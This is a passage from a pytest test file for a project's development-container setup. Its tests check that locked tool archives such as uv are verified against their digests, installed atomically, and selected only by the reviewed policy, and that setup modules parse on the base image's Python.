) -> None:
    from tools import devcontainer_setup

    def unavailable(*_args: object, **_kwargs: object) -> None:
        raise devcontainer_setup.DevcontainerSetupError("no reviewed development container profile is qualified for x")

    monkeypatch.setattr(devcontainer_setup, "setup", unavailable)
    assert devcontainer_setup.main([]) == 1
    assert (
        capsys.readouterr().err == "devcontainer-setup: no reviewed development container profile is qualified for x\n"
    )


def test_setup_does_not_report_a_defect_as_a_setup_failure(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    from tools import devcontainer_setup

    def defective(*_args: object, **_kwargs: object) -> None:
        raise RuntimeError("setup defect")

    monkeypatch.setattr(devcontainer_setup, "setup", defective)
    with pytest.raises(RuntimeError, match="setup defect"):
        devcontainer_setup.main([])
    assert "devcontainer-setup:" not in capsys.readouterr().err


def test_a_selection_parsing_defect_is_not_reported_as_an_invalid_response(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from tools import tooling_policy_gate
    from tools.tool_versions import GITLEAKS_VERSION

    def defective(_value: object) -> None:
        raise TypeError("projection defect")

    monkeypatch.setattr(tooling_policy_gate, "locked_installed_tree", defective)
    document = _reviewed_selection("gitleaks", GITLEAKS_VERSION)
    with pytest.raises(TypeError, match="projection defect"):
        tooling_policy_gate._selection_from_document(document, "public-linux-x86_64")


def test_the_locked_uv_client_installs_only_from_its_verified_archive(tmp_path: Path) -> None:
    from tools import bootstrap_profile

    kit = tmp_path / "kit"
    (kit / "archives" / "uv").mkdir(parents=True)
    (kit / "archives" / "uv" / "uv-x86_64-unknown-linux-gnu.tar.gz").write_bytes(b"not the reviewed archive")
    with pytest.raises(InvalidInputError) as caught:
        bootstrap_profile.install_uv_payload("container-ubuntu-24.04-x86_64", kit, "uv")
    assert "differs from the validated lock" in str(caught.value)


def _uv_kit(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, members: dict[str, bytes | str]) -> Path:
    """Stage one uv archive and bind the host selection to its exact digest and size.

    A ``str`` member value is a symlink target; ``bytes`` is regular file content.
    """

    import hashlib
    import io
    import tarfile

    from tools import bootstrap_profile

    kit = tmp_path / "kit"
    archive = kit / "archives" / "uv" / "uv.tar.gz"
    archive.parent.mkdir(parents=True)
    with tarfile.open(archive, mode="w:gz") as bundle:
        for name, content in members.items():
            info = tarfile.TarInfo(name)
            if isinstance(content, str):
                info.type = tarfile.SYMTYPE
                info.linkname = content
                bundle.addfile(info)
            else:
                info.size = len(content)
                info.mode = 0o644
                bundle.addfile(info, io.BytesIO(content))
    raw = {
        "path": "uv.tar.gz",
        "sha256": hashlib.sha256(archive.read_bytes()).hexdigest(),
        "size": archive.stat().st_size,
    }
    selection = {"uv": {"artifact_id": "uv", "platform": {"raw_manifest": [raw]}}}
    monkeypatch.setattr(bootstrap_profile, "_load_host_selection", lambda _host: ({}, selection, "0" * 64))
    return kit


def test_the_locked_uv_client_is_extracted_as_new_executables(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from tools import bootstrap_profile

    kit = _uv_kit(tmp_path, monkeypatch, {"uv-root/uv": b"uv", "uv-root/uvx": b"uvx"})
    result = bootstrap_profile.install_uv_payload(CONTAINER_HOST_PROFILE_ID, kit, "uv")
    assert result == {"artifact_id": "uv", "path": "bin/uv", "extra_path": "bin/uvx"}
    for name in ("uv", "uvx"):
        installed = kit / "bin" / name
        assert installed.read_bytes() == name.encode()
        assert installed.stat().st_mode & 0o111 == 0o111
    with pytest.raises(InvalidInputError, match="destination uv must be new"):
        bootstrap_profile.install_uv_payload(CONTAINER_HOST_PROFILE_ID, kit, "uv")


@pytest.mark.parametrize(
    ("members", "reason"),
    [
        ({"uv-root/uv": b"uv", "uv-root/uvx": "uv"}, "unexpected shape"),
        ({"uv-root/uv": b"uv", "other-root/uvx": b"uvx"}, "unexpected shape"),
        ({"uv-root/uv": b"uv"}, "omits its uvx client"),
    ],
)
def test_an_unexpected_uv_archive_shape_is_refused(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, members: dict[str, bytes | str], reason: str
) -> None:
    from tools import bootstrap_profile

    kit = _uv_kit(tmp_path, monkeypatch, members)
    with pytest.raises(InvalidInputError, match=reason):
        bootstrap_profile.install_uv_payload(CONTAINER_HOST_PROFILE_ID, kit, "uv")


def test_uv_and_uvx_install_together(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A failure on either client never leaves the other installed (#2080)."""

    from tools import bootstrap_profile

    kit = _uv_kit(tmp_path / "occupied", monkeypatch, {"uv-root/uv": b"uv", "uv-root/uvx": b"uvx"})
    (kit / "bin").mkdir()
    (kit / "bin" / "uvx").write_bytes(b"")
    with pytest.raises(InvalidInputError, match="destination uvx must be new"):
        bootstrap_profile.install_uv_payload(CONTAINER_HOST_PROFILE_ID, kit, "uv")
    assert not (kit / "bin" / "uv").exists()


@pytest.mark.parametrize(
    ("refused", "reason"),
    [
        ("uvx", "could not install its uvx client in the kit root"),
        ("bin", "could not be moved into the kit root"),
    ],
)
def test_a_failed_uv_move_leaves_no_client(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, refused: str, reason: str
) -> None:
    from tools import bootstrap_profile

    kit = _uv_kit(tmp_path, monkeypatch, {"uv-root/uv": b"uv", "uv-root/uvx": b"uvx"})
    original_rename = Path.rename

    def failing_rename(self: Path, target: Path) -> Path:
        if Path(target).name == refused:
            raise OSError(errno.EIO, "simulated host failure")
        return original_rename(self, target)

    monkeypatch.setattr(Path, "rename", failing_rename)
    with pytest.raises(OperationalError, match=reason):
        bootstrap_profile.install_uv_payload(CONTAINER_HOST_PROFILE_ID, kit, "uv")
    assert list((kit / "bin").iterdir()) == []


def test_uv_install_keeps_an_unrelated_file_in_the_kit(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from tools import bootstrap_profile

    kit = _uv_kit(tmp_path, monkeypatch, {"uv-root/uv": b"uv", "uv-root/uvx": b"uvx"})
    (kit / "bin").mkdir()
    (kit / "bin" / "other").write_bytes(b"unrelated")
    with pytest.raises(OperationalError, match="could not be moved into the kit root"):
        bootstrap_profile.install_uv_payload(CONTAINER_HOST_PROFILE_ID, kit, "uv")
    assert [(entry.name, entry.read_bytes()) for entry in (kit / "bin").iterdir()] == [("other", b"unrelated")]


def test_a_uv_payload_outside_the_host_selection_is_refused(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from tools import bootstrap_profile

    kit = _uv_kit(tmp_path, monkeypatch, {"uv-root/uv": b"uv", "uv-root/uvx": b"uvx"})
    with pytest.raises(InvalidInputError, match="not selected by the host profile"):
        bootstrap_profile.install_uv_payload(CONTAINER_HOST_PROFILE_ID, kit, "uv-unreviewed")


def _launcher_selection(document: dict, *, version: str):
    """Parse one validator response through the launcher's closed selection boundary."""

    from tools import tooling_policy_gate

    selection, selected_profile_ids = tooling_policy_gate._selection_from_document(document, "public-linux-x86_64")
    if not tooling_policy_gate._selection_is_valid(
        selection,
        selected_profile_ids,
        artifact_id=document["artifact_id"],
        version=version,
        platform_id="linux-x86_64",
        profile_id="public-linux-x86_64",
    ):
        raise tooling_policy_gate.ArtifactPolicyError(
            "development artifact policy failed before acquisition: invalid selection"
        )
    return selection


def _reviewed_selection(artifact_id: str, version: str) -> dict:
    from tools.check_tooling_artifact_policy import select_tooling_artifact

    return select_tooling_artifact(
        REPO_ROOT,
        artifact_id=artifact_id,
        version=version,
        platform_id="linux-x86_64",
        profile_id="public-linux-x86_64",
    )


def test_the_launcher_admits_the_base_image_by_its_closed_installed_identity() -> None:
    from tools.tool_versions import DEVCONTAINER_BASE_IMAGE_VERSION

    document = _reviewed_selection(BASE_IMAGE_ARTIFACT_ID, DEVCONTAINER_BASE_IMAGE_VERSION)
    selection = _launcher_selection(document, version=DEVCONTAINER_BASE_IMAGE_VERSION)
    assert selection.installed_manifest == ()
    assert dict(selection.installed_identity) == document["platform"]["installed_identity"]


def test_the_launcher_never_admits_a_non_image_artifact_by_identity_alone() -> None:
    from tools.tool_versions import GITLEAKS_VERSION

    document = _reviewed_selection("gitleaks", GITLEAKS_VERSION)
    document["platform"].pop("installed_manifest")
    document["platform"]["installed_identity"] = {
        "implementation": "gitleaks",
        "version": GITLEAKS_VERSION,
        "abi": "native",
        "target": "x86_64-unknown-linux-gnu",
    }
    with pytest.raises(ArtifactPolicyError, match="failed before acquisition"):
        _launcher_selection(document, version=GITLEAKS_VERSION)


def test_setup_runs_each_step_in_order_and_announces_readiness(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    from tools import devcontainer_setup, tooling_policy_gate

    order: list[str] = []
    monkeypatch.setattr(tooling_policy_gate, "host_platform_id", lambda: "linux-x86_64")
    monkeypatch.setattr(
        devcontainer_setup, "container_host_profile_id", lambda _root, platform: order.append(platform) or "profile"
    )
    monkeypatch.setattr(devcontainer_setup, "prepare_kit", lambda host, kit: order.append(f"kit:{host}:{kit.name}"))
    monkeypatch.setattr(devcontainer_setup, "sync_projects", lambda _root, _kit: order.append("sync"))
    monkeypatch.setattr(devcontainer_setup, "install_generic_tools", lambda _root, _kit: order.append("tools"))
    monkeypatch.setattr(
        devcontainer_setup, "install_git_hooks", lambda _root, _kit: order.append("hooks") or "installed"
    )
    devcontainer_setup.setup(REPO_ROOT, kit_root=tmp_path / "raes-bootstrap")
    assert order == ["linux-x86_64", "kit:profile:raes-bootstrap", "sync", "tools", "hooks"]
    output = capsys.readouterr().out
    assert output.startswith("RAES development container setup (linux-x86_64)\n")
    assert output.rstrip().endswith("full verification runs in CI/CD.")


def test_setup_verifies_generic_tools_through_the_locked_tool_environment(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from tools import devcontainer_setup

    calls: list[tuple[list[str], Path, dict[str, str]]] = []
    monkeypatch.setattr(
        devcontainer_setup,
        "_run",
        lambda argv, root, env: calls.append((list(argv), root, dict(env))),
    )
    kit = tmp_path / "kit"

    devcontainer_setup.install_generic_tools(REPO_ROOT, kit)

    assert calls == [
        (
            [
                str(kit / "bin" / "uv"),
                "run",
                "--project",
                "implementations/tooling/python",
                "--frozen",
                "--no-default-groups",
                "python",
                "-m",
                "tools.bootstrap_profile",
                "generic-tools",
            ],
            REPO_ROOT,
            {**os.environ, "UV_PYTHON_DOWNLOADS": "never"},
        )
    ]


def test_a_failing_setup_command_stops_setup_with_its_exit_code(tmp_path: Path) -> None:
    from tools.devcontainer_setup import DevcontainerSetupError, _run

    with pytest.raises(DevcontainerSetupError, match="exit code 3"):
        _run(["/bin/sh", "-c", "exit 3"], tmp_path, {"PATH": "/usr/bin:/bin"})
    with pytest.raises(DevcontainerSetupError, match="could not run"):
        _run([str(tmp_path / "missing-client")], tmp_path, {"PATH": "/usr/bin:/bin"})


def test_setup_installs_hooks_through_the_locked_tool_environment(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import subprocess

    from tools import devcontainer_setup

    checkout = tmp_path / "checkout"
    subprocess.run(["git", "init", "-q", str(checkout)], check=True)
    calls: list[list[str]] = []
    monkeypatch.setattr(devcontainer_setup, "_run", lambda argv, _root, _env: calls.append(list(argv)))
    kit = tmp_path / "raes-bootstrap"
    assert devcontainer_setup.install_git_hooks(checkout, kit) == "installed"
    assert calls == [
        [
            str(kit / "bin" / "uv"),
            "run",
            "--project",
            "implementations/tooling/python",
            "--frozen",
            "--no-default-groups",
            "pre-commit",
            "install",
        ]
    ]


def test_native_host_sizing_is_not_a_second_policy_schema(tmp_path: Path) -> None:
    assert not _config_refusals(tmp_path, "hostRequirements", {"gpu": True, "memory": "16gb"})


# The image runs `tools.devcontainer_setup` with the Ubuntu 24.04 python3
# (CPython 3.12) before the locked CPython 3.14 exists. The setup also runs the
# tooling policy validator script with that interpreter.
_BASE_IMAGE_RELEASE = "24.04"
_BASE_IMAGE_PYTHON = (3, 12)
_BASE_IMAGE_ENTRY_MODULES = ("tools.devcontainer_setup", "tools.check_tooling_artifact_policy")
# The setup modules import repository tooling under `tools` and
# `implementations`, and the standard-library-only shared exception and
# logging modules from the source tree (ADR-116), so the closure follows all.
_IMPORT_ROOTS = {
    "tools": REPO_ROOT,
    "implementations": REPO_ROOT,
    "raes_contracts": REPO_ROOT / "implementations" / "python" / "packages",
}


def _setup_import_closure() -> dict[str, Path]:
    """Return the repository modules that the base-image interpreter can import.

    Each key is the module path relative to its import root, the form the Ruff
    target-version table uses.
    """

    return _import_closure(_BASE_IMAGE_ENTRY_MODULES, _IMPORT_ROOTS)


def _imported_modules(module: str, path: Path, roots: dict[str, Path]) -> list[str]:
    """Return the absolute names of the modules under ``roots`` that one module imports."""

    package = module if path.name == "__init__.py" else module.rpartition(".")[0]
    found: list[str] = []
    for node in ast.walk(ast.parse(path.read_text(encoding="utf-8"))):
        if isinstance(node, ast.ImportFrom):
            if node.level:
                # A relative import names a module in the package of the importer, up one package for each extra dot.
                base = package.rsplit(".", node.level - 1)[0]
                target = f"{base}.{node.module}" if node.module else base
            else:
                target = node.module or ""
            if target.split(".")[0] in roots:
                found.append(target)
                found.extend(f"{target}.{alias.name}" for alias in node.names)
        elif isinstance(node, ast.Import):
            found.extend(alias.name for alias in node.names if alias.name.split(".")[0] in roots)
    return found


def _import_closure(entry_modules: tuple[str, ...], roots: dict[str, Path]) -> dict[str, Path]:
    """Follow absolute and relative imports from the entry modules across the import roots."""

    seen: dict[str, Path] = {}
    pending = list(entry_modules)
    while pending:
        module = pending.pop()
        root = roots[module.split(".")[0]]
        relative = module.replace(".", "/")
        candidates = (root / f"{relative}.py", root / relative / "__init__.py")
        path = next((candidate for candidate in candidates if candidate.is_file()), None)
        if module in seen or path is None:
            continue
        seen[module] = path
        parts = module.split(".")
        pending.extend(".".join(parts[:index]) for index in range(1, len(parts)))
        pending.extend(_imported_modules(module, path, roots))
    return {path.relative_to(roots[module.split(".")[0]]).as_posix(): path for module, path in seen.items()}


def test_container_setup_modules_parse_on_the_base_image_interpreter() -> None:
    lock = _load(ARTIFACT_LOCK_PATH)
    (base_image,) = [item for item in lock["artifacts"] if item["artifact_id"] == BASE_IMAGE_ARTIFACT_ID]
    assert base_image["version"] == _BASE_IMAGE_RELEASE
    closure = _setup_import_closure()
    assert {
        "tools/bootstrap_profile.py",
        "tools/check_tooling_artifact_policy.py",
        "raes_contracts/errors.py",
        "raes_contracts/operational_logging.py",
    } <= closure.keys()
    for relative, path in sorted(closure.items()):
        ast.parse(path.read_text(encoding="utf-8"), relative, feature_version=_BASE_IMAGE_PYTHON)


def test_lint_keeps_the_container_setup_modules_on_base_image_syntax() -> None:
    pyproject = tomllib.loads((REPO_ROOT / "implementations/python/pyproject.toml").read_text(encoding="utf-8"))
    target = "py{}{}".format(*_BASE_IMAGE_PYTHON)
    assert pyproject["tool"]["ruff"]["per-file-target-version"] == {
        f"**/{relative}": target for relative in sorted(_setup_import_closure())
    }
